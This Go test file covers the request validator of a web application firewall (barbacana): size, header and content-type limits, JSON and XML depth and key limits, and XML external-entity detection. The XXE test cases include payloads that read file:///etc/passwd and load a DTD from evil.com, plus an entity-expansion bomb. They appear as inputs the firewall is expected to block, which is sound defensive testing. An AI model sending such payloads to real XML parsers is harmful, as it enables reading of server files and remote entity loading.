package request

import (
	"context"
	"fmt"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/barbacana-waf/barbacana/internal/config"
)

func testCfg() config.Resolved {
	return config.Resolved{
		ID:      "test",
		Mode:    config.ModeBlocking,
		Disable: map[string]bool{},
		Accept: config.ResolvedAccept{
			Methods:           []string{"GET", "POST", "PUT", "DELETE"},
			ContentTypes:      []string{},
			MaxBodySize:       10 * 1024 * 1024,
			MaxURLLength:      8192,
			MaxHeaderSize:     16 * 1024,
			MaxHeaderCount:    100,
			RequireHostHeader: true,
		},
		Inspection: config.ResolvedInspection{
			JSONDepth:         20,
			JSONKeys:          1000,
			XMLDepth:          20,
			XMLEntities:       100,
			EvaluationTimeout: 50 * time.Millisecond,
		},
		Protocol:           config.ResolvedProtocol{},
		RunJSONParser:      true,
		RunXMLParser:       true,
		RunMultipartParser: true,
		RunFormParser:      true,
	}
}

func TestAllowedMethods(t *testing.T) {
	v := NewValidator(testCfg())
	r := httptest.NewRequest("TRACE", "/", nil)
	d := v.ValidateRequest(context.Background(), r)
	if !d.Block || d.Protection != AllowedMethods {
		t.Errorf("expected TRACE blocked, got: %+v", d)
	}
}

func TestAllowedMethodPass(t *testing.T) {
	v := NewValidator(testCfg())
	r := httptest.NewRequest("GET", "/api", nil)
	r.Header.Set("Host", "example.com")
	d := v.ValidateRequest(context.Background(), r)
	if d.Block {
		t.Errorf("GET should pass, got: %+v", d)
	}
}

func TestBodySize(t *testing.T) {
	cfg := testCfg()
	cfg.Accept.MaxBodySize = 100
	v := NewValidator(cfg)
	body := strings.NewReader(strings.Repeat("x", 200))
	r := httptest.NewRequest("POST", "/", body)
	r.Header.Set("Host", "example.com")
	r.Header.Set("Content-Type", "application/json")
	r.ContentLength = 200
	d := v.ValidateRequest(context.Background(), r)
	if !d.Block || d.Protection != MaxBodySize {
		t.Errorf("expected body size block, got: %+v", d)
	}
}

func TestURLLength(t *testing.T) {
	cfg := testCfg()
	cfg.Accept.MaxURLLength = 50
	v := NewValidator(cfg)
	r := httptest.NewRequest("GET", "/"+strings.Repeat("a", 100), nil)
	r.Header.Set("Host", "example.com")
	d := v.ValidateRequest(context.Background(), r)
	if !d.Block || d.Protection != MaxURLLength {
		t.Errorf("expected URL length block, got: %+v", d)
	}
}

func TestHeaderCount(t *testing.T) {
	cfg := testCfg()
	cfg.Accept.MaxHeaderCount = 5
	v := NewValidator(cfg)
	r := httptest.NewRequest("GET", "/", nil)
	r.Header.Set("Host", "example.com")
	for i := 0; i < 10; i++ {
		r.Header.Add("X-Test", "value")
	}
	d := v.ValidateRequest(context.Background(), r)
	if !d.Block || d.Protection != MaxHeaderCount {
		t.Errorf("expected header count block, got: %+v", d)
	}
}

func TestContentTypeGating(t *testing.T) {
	cfg := testCfg()
	cfg.Accept.ContentTypes = []string{"application/json"}
	v := NewValidator(cfg)
	r := httptest.NewRequest("POST", "/", strings.NewReader("<xml/>"))
	r.Header.Set("Host", "example.com")
	r.Header.Set("Content-Type", "application/xml")
	r.ContentLength = 6
	d := v.ValidateRequest(context.Background(), r)
	if !d.Block {
		t.Error("expected XML content-type to be rejected for JSON-only route")
	}
}

func TestJSONDepthLimit(t *testing.T) {
	cfg := testCfg()
	cfg.Inspection.JSONDepth = 3
	v := NewValidator(cfg)
	deep := `{"a":{"b":{"c":{"d":"e"}}}}`
	d := v.ValidateJSONBody(context.Background(), []byte(deep))
	if !d.Block || d.Protection != JSONDepthLimit {
		t.Errorf("expected JSON depth block, got: %+v", d)
	}
}

func TestJSONDepthOK(t *testing.T) {
	v := NewValidator(testCfg())
	simple := `{"a":"b","c":"d"}`
	d := v.ValidateJSONBody(context.Background(), []byte(simple))
	if d.Block {
		t.Errorf("simple JSON should pass, got: %+v", d)
	}
}

func TestXMLDepthLimit(t *testing.T) {
	cfg := testCfg()
	cfg.Inspection.XMLDepth = 2
	v := NewValidator(cfg)
	deep := `<a><b><c><d>e</d></c></b></a>`
	d := v.ValidateXMLBody(context.Background(), []byte(deep))
	if !d.Block || d.Protection != XMLDepthLimit {
		t.Errorf("expected XML depth block, got: %+v", d)
	}
}

func TestJSONOnlyRouteSkipsXML(t *testing.T) {
	cfg := testCfg()
	cfg.RunXMLParser = false
	v := NewValidator(cfg)
	deep := `<a><b><c><d>e</d></c></b></a>`
	d := v.ValidateXMLBody(context.Background(), []byte(deep))
	if d.Block {
		t.Error("XML should not be parsed on JSON-only route")
	}
}

func TestCountXMLEntities(t *testing.T) {
	tests := []struct {
		name string
		xml  string
		want int
	}{
		{"no entities", `<?xml version="1.0"?><a><b>hello</b></a>`, 0},
		{"predefined entities are text", `<a>1 &lt; 2 &amp;&amp; 3 &gt; 2 &quot;x&quot; &apos;y&apos;</a>`, 0},
		{"character references are text", `<a>&#60;&#x3C;</a>`, 0},
		{"one declaration, no use", `<!DOCTYPE a [<!ENTITY x "y">]><a/>`, 1},
		{"declaration plus twelve references", `<!DOCTYPE a [<!ENTITY x "data">]><a>` + strings.Repeat("&x;", 12) + `</a>`, 13},
		{"nested declarations", `<!DOCTYPE a [<!ENTITY l0 "x"><!ENTITY l1 "&l0;&l0;&l0;"><!ENTITY l2 "&l1;&l1;&l1;">]><a>&l2;</a>`, 10}, // 3 declarations + 3 + 3 references inside them + 1 in the body
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := countXMLEntities([]byte(tt.xml)); got != tt.want {
				t.Errorf("countXMLEntities = %d, want %d", got, tt.want)
			}
		})
	}
}

// An expansion bomb is one DOCTYPE however many entities it declares and the
// first reference stops Go's decoder, so the count has to come from the bytes.
func TestAnalyzeXMLCountsBombReferencesPastParseError(t *testing.T) {
	bomb := `<?xml version="1.0"?><!DOCTYPE bomb [<!ENTITY x "data">]><root>` + strings.Repeat("&x;", 150) + `</root>`
	_, entities, err := analyzeXML([]byte(bomb))
	if err != nil {
		t.Fatal(err)
	}
	if entities != 151 {
		t.Errorf("entities = %d, want 151 (1 declaration + 150 references)", entities)
	}
}

func TestXMLExternalEntities(t *testing.T) {
	tests := []struct {
		name    string
		xml     string
		blocked bool
	}{
		{"external DOCTYPE", `<!DOCTYPE x SYSTEM "//x/x" ><x>a</x>`, true},
		{"external DOCTYPE with public id", `<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd"><html/>`, true},
		{"entity SYSTEM", `<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`, true},
		{"parameter entity SYSTEM", `<!DOCTYPE x [ <!ENTITY % y SYSTEM "//y/y" > %y; ]><x>a</x>`, true},
		{"parameter entity PUBLIC", `<?xml version="1.0"?><!DOCTYPE x [<!ENTITY % xxe PUBLIC "any_text" "http://evil.com/evil.dtd">%xxe;]><root>&xxe;</root>`, true},
		{"lower case keywords", `<!doctype x system "//x/x"><x/>`, true},
		{"internal entity only", `<!DOCTYPE x [<!ENTITY y "text">]><x>&y;</x>`, false},
		{"plain document", `<?xml version="1.0"?><a><b>hello</b></a>`, false},
		{"SYSTEM as ordinary text", `<a><b>the SYSTEM is down</b></a>`, false},
		{"namespaced SOAP", `<?xml version="1.0"?><soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Body/></soapenv:Envelope>`, false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			d := NewValidator(testCfg()).ValidateXMLBody(context.Background(), []byte(tt.xml))
			if d.Block != tt.blocked {
				t.Fatalf("Block = %v, want %v (%+v)", d.Block, tt.blocked, d)
			}
			if d.Block && d.Protection != XMLExternalEntity {
				t.Errorf("Protection = %q, want %q", d.Protection, XMLExternalEntity)
			}
		})
	}
}

func TestXMLExternalEntitiesLeafCanBeDisabled(t *testing.T) {
	cfg := testCfg()
	cfg.Disable[XMLExternalEntity] = true
	d := NewValidator(cfg).ValidateXMLBody(context.Background(), []byte(`<!DOCTYPE x SYSTEM "//x/x"><x/>`))
	if d.Block {
		t.Errorf("blocked with the leaf disabled: %+v", d)
	}
}

func TestXMLExternalEntityRunsWithoutXMLParser(t *testing.T) {
	cfg := testCfg()
	cfg.RunXMLParser = false
	v := NewValidator(cfg)
	xxe := `<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>`
	d := v.ValidateXMLBody(context.Background(), []byte(xxe))
	if !d.Block || d.Protection != XMLExternalEntity {
		t.Errorf("expected XXE block even when the XML parser is off, got: %+v", d)
	}
}

func TestContentTypeGatingAppliesToAnyMethodWithBody(t *testing.T) {
	cfg := testCfg()
	cfg.Accept.ContentTypes = []string{"application/json"}
	v := NewValidator(cfg)
	for _, method := range []string{"DELETE", "GET", "POST"} {
		r := httptest.NewRequest(method, "/", strings.NewReader("<xml/>"))
		r.Header.Set("Content-Type", "Application/XML")
		r.ContentLength = 6
		if d := v.ValidateRequest(context.Background(), r); !d.Block || d.Protection != RequireContentType {
			t.Errorf("%s with an XML body on a JSON-only route: got %+v, want 415 block", method, d)
		}
		// No body: nothing to gate.
		r = httptest.NewRequest(method, "/", nil)
		r.Header.Set("Content-Type", "application/xml")
		if d := v.ValidateRequest(context.Background(), r); d.Block {
			t.Errorf("%s without a body was blocked: %+v", method, d)
		}
	}
}

func TestContentTypeAllowlistIsCaseInsensitive(t *testing.T) {
	cfg := testCfg()
	cfg.Accept.ContentTypes = []string{"application/json"}
	v := NewValidator(cfg)
	r := httptest.NewRequest("POST", "/", strings.NewReader("{}"))
	r.Header.Set("Content-Type", "Application/JSON; charset=utf-8")
	r.ContentLength = 2
	if d := v.ValidateRequest(context.Background(), r); d.Block {
		t.Errorf("mixed-case allowed type was blocked: %+v", d)
	}
}

func TestUnparseableContentTypeRejected(t *testing.T) {
	v := NewValidator(testCfg())
	r := httptest.NewRequest("POST", "/", strings.NewReader("x"))
	r.Header.Set("Content-Type", "application/json; =bad")
	r.ContentLength = 1
	if d := v.ValidateRequest(context.Background(), r); !d.Block || d.Protection != RequireContentType {
		t.Errorf("unparseable Content-Type with a body: got %+v, want %s block", d, RequireContentType)
	}
}

func jsonKeyCfg(limit int) *Validator {
	cfg := testCfg()
	cfg.Inspection.JSONKeys = limit
	cfg.Inspection.JSONDepth = 100
	return NewValidator(cfg)
}

func TestJSONKeyCountIgnoresValueTypes(t *testing.T) {
	const n = 1800
	var num, str, nested strings.Builder
	num.WriteString("{")
	str.WriteString("{")
	nested.WriteString("{")
	for i := 0; i < n; i++ {
		if i > 0 {
			num.WriteString(",")
			str.WriteString(",")
			nested.WriteString(",")
		}
		fmt.Fprintf(&num, `"k%d":%d`, i, i)
		fmt.Fprintf(&str, `"k%d":"v"`, i)
		fmt.Fprintf(&nested, `"k%d":[1,"x",{}]`, i)
	}
	num.WriteString("}")
	str.WriteString("}")
	nested.WriteString("}")
	v := jsonKeyCfg(1000)
	for name, body := range map[string]string{"numeric": num.String(), "string": str.String(), "nested": nested.String()} {
		d := v.ValidateJSONBody(context.Background(), []byte(body))
		if !d.Block || d.Protection != JSONKeyLimit {
			t.Errorf("%s members: expected key-limit block, got %+v", name, d)
		}
	}
	// Exactly at the limit passes.
	if d := jsonKeyCfg(n).ValidateJSONBody(context.Background(), []byte(num.String())); d.Block {
		t.Errorf("at limit should pass, got %+v", d)
	}
}

func TestJSONArrayOfStringsCountsNoKeys(t *testing.T) {
	arr := "[" + strings.Repeat(`"s",`, 2499) + `"s"]`
	if d := jsonKeyCfg(1000).ValidateJSONBody(context.Background(), []byte(arr)); d.Block {
		t.Errorf("array of strings must not count as keys, got %+v", d)
	}
	objs := "[" + strings.Repeat(`{"a":1,"b":2},`, 600) + `{"a":1}]`
	d := jsonKeyCfg(1000).ValidateJSONBody(context.Background(), []byte(objs))
	if !d.Block || d.Protection != JSONKeyLimit {
		t.Errorf("objects inside an array must count, got %+v", d)
	}
}

func TestJSONDepthExceededThenBroken(t *testing.T) {
	cfg := testCfg()
	cfg.Inspection.JSONDepth = 5
	v := NewValidator(cfg)
	body := strings.Repeat(`{"a":`, 10) + `1 oops`
	d := v.ValidateJSONBody(context.Background(), []byte(body))
	if !d.Block || d.Protection != JSONDepthLimit {
		t.Errorf("expected depth block, got %+v", d)
	}
}

func TestJSONInvalidBeforeLimitAllowed(t *testing.T) {
	d := jsonKeyCfg(1000).ValidateJSONBody(context.Background(), []byte(`{"a":1,,}`))
	if d.Block {
		t.Errorf("syntax error before any limit is left to malformed-body rule, got %+v", d)
	}
}

func TestAnalyzeJSONStopsEarly(t *testing.T) {
	// A key past the limit followed by a huge tail: analysis must not read the tail.
	body := []byte(`{"a":1,"b":2,"c":3` + strings.Repeat(",", 50<<20))
	start := time.Now()
	_, keys, err := analyzeJSON(body, 100, 2)
	if err != nil || keys != 3 {
		t.Fatalf("keys=%d err=%v, want 3 nil", keys, err)
	}
	if time.Since(start) > 500*time.Millisecond {
		t.Errorf("analysis did not stop promptly: %v", time.Since(start))
	}
}

// A request of undeclared length (chunked, HTTP/2 without END_STREAM) may
// have no body at all: it is not judged for a missing Content-Type until the
// body has been read.
func TestMissingContentTypeWithUndeclaredLength(t *testing.T) {
	v := NewValidator(testCfg())
	r := httptest.NewRequest("GET", "/", nil)
	r.ContentLength = -1
	if d := v.ValidateRequest(context.Background(), r); d.Block {
		t.Errorf("bodiless request of undeclared length was blocked: %+v", d)
	}
	if d := v.ValidateUndeclaredBody(r, nil); d.Block {
		t.Errorf("empty body of undeclared length was blocked: %+v", d)
	}
	if d := v.ValidateUndeclaredBody(r, []byte("x")); !d.Block || d.Protection != RequireContentType {
		t.Errorf("body of undeclared length without Content-Type: got %+v, want %s block", d, RequireContentType)
	}
	r.Header.Set("Content-Type", "text/plain")
	if d := v.ValidateUndeclaredBody(r, []byte("x")); d.Block {
		t.Errorf("declared Content-Type was blocked: %+v", d)
	}
}
